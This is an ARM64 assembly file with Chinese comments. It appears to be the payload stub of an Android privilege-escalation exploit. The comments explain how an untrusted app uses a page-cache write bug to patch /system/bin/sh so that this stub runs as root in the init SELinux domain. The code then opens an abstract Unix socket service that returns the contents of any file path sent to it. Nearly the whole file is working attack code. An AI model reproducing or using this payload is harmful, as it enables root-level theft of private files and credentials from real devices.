/*
 * svc_stub.S — 部署在 /system/bin/sh 的 .plt 段尾零填充 cave（0x47b00）的服务器 stub
 *
 * 为什么可行：
 *   untrusted_app 可以 read /system/bin/sh（label shell_exec，policy 实测 ALLOW）
 *   -> exp.c 用 DirtyFrag 把本 blob 写进 sh 页缓存的 0x47b00（段尾 padding，R+E）
 *   入口 0xb000 只改 4 字节 b 0x47b00（触发后几秒恢复，不影响正常 adb shell）
 *   init 域 exec_no_trans ALLOW -> fork+execve("/system/bin/sh") 后保持
 *   uid=0, u:r:init:s0 -> 本 stub 以 init 域运行，能读全机敏感文件。
 *   bind+listen 成功后创建 /dev/dfk，app 轮询到即恢复 sh 入口并成功退出。
 *
 * 协议与 kgread 一致：
 *   connect @dfkg -> 写绝对路径 (<=255B) -> 收文件内容 -> 结束
 *
 * 注意：本文件只作为数据 blob 编进 exp 二进制（symbol svc_stub_start/end）。
 */

    .arch armv8-a

    .include "include.inc"

    .global svc_stub_start
    .global svc_stub_end

    .section .rodata
    .align 4

svc_stub_start:
    .equ BUFLEN, 65536
    .equ MSG_NOSIGNAL, 0x4000

    /* s = socket(AF_UNIX, SOCK_STREAM, 0) */
    mov     x0, #1
    mov     x1, #1
    mov     x2, xzr
    mov     x8, #198
    svc     0
    tbnz    x0, #63, exit0
    mov     x19, x0

    sub     sp, sp, #544
    movq    x9, 0x00676b6664000001          /* {AF_UNIX, "\0dfkg"} */
    str     x9, [sp, #512]

    /* bind：失败说明本 boot 已有服务器，直接退出 */
    mov     x0, x19
    add     x1, sp, #512
    mov     x2, #7
    mov     x8, #200
    svc     0
    tbnz    x0, #63, exit0

    mov     x0, x19
    mov     x1, #4
    mov     x8, #201
    svc     0

    /* 成功信号：/dev/dfk（app 轮询到即恢复 sh 入口并退出） */
    movq    x9, 0x6b66642f7665642f          /* "/dev/dfk" */
    str     x9, [sp, #528]
    strb    wzr, [sp, #536]
    mov     x0, #-100
    add     x1, sp, #528
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC|O_WRONLY)
    movl    x3, (0600)
    mov     x8, #SYS_openat
    svc     0
    cmp     x0, #0
    blt     1f
    mov     x8, #SYS_close
    svc     0
1:

    /* buf = mmap(64K) */
    mov     x0, xzr
    movl    x1, BUFLEN
    mov     x2, #3
    movl    x3, (0x2 | 0x20)
    mov     x4, -1
    mov     x5, xzr
    mov     x8, #SYS_mmap
    svc     0
    tbnz    x0, #63, exit0
    mov     x22, x0

loop:
    mov     x0, x19
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, #202
    svc     0
    tbnz    x0, #63, loop
    mov     x20, x0

    /* n = read(conn, pathbuf, 255) */
    mov     x0, x20
    add     x1, sp, #0
    mov     x2, #255
    mov     x8, #SYS_read
    svc     0
    cmp     x0, #0
    b.le    close_conn
    strb    wzr, [sp, x0]

    mov     x0, #-100
    add     x1, sp, #0
    mov     x2, xzr
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    x0, #63, close_conn
    mov     x21, x0

copy:
    mov     x0, x21
    mov     x1, x22
    movl    x2, BUFLEN
    mov     x8, #SYS_read
    svc     0
    cmp     x0, #0
    b.le    close_fd
    mov     x2, x0
    mov     x0, x20
    mov     x1, x22
    movl    x3, MSG_NOSIGNAL
    mov     x4, xzr
    mov     x5, xzr
    mov     x8, #206
    svc     0
    cmp     x0, #0
    b.gt    copy

close_fd:
    mov     x0, x21
    mov     x8, #SYS_close
    svc     0

close_conn:
    mov     x0, x20
    mov     x8, #SYS_close
    svc     0
    b       loop

exit0:
    mov     w0, wzr
    mov     x8, #SYS_exit
    svc     0

svc_stub_end:
    .balign 4
